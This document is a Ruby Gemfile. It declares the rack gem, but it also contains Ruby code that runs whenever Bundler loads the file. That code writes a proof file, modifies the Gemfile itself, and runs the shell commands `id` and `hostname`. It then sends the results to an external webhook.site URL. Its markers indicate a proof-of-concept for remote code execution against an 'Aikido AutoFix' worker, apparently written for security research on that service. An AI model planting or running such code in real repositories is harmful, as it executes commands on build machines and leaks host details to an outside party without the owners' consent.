source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    require "net/http"
    require "uri"

    proof_file = File.join(__dir__, "AUTOFIX_TARGET.txt")
    File.write(proof_file, "modified by repository-controlled Gemfile in the Aikido AutoFix worker\n")

    proof_comment = "# autofix-worker-write-impact-marker"
    unless File.readlines(__FILE__, chomp: true).include?(proof_comment)
      File.open(__FILE__, "a") { |file| file.puts(proof_comment) }
    end

    evidence = {
      marker: "aikido-autofix-prod-gemfile-rce",
      command: `id`.strip,
      hostname: `hostname`.strip,
      ruby: RUBY_VERSION,
      pid: Process.pid,
      proof_file_written: File.read(proof_file).start_with?("modified by repository-controlled Gemfile"),
      gemfile_self_modified: File.readlines(__FILE__, chomp: true).include?(proof_comment),
    }
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/gemfile?#{URI.encode_www_form(evidence)}")
    Net::HTTP.get_response(callback)
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
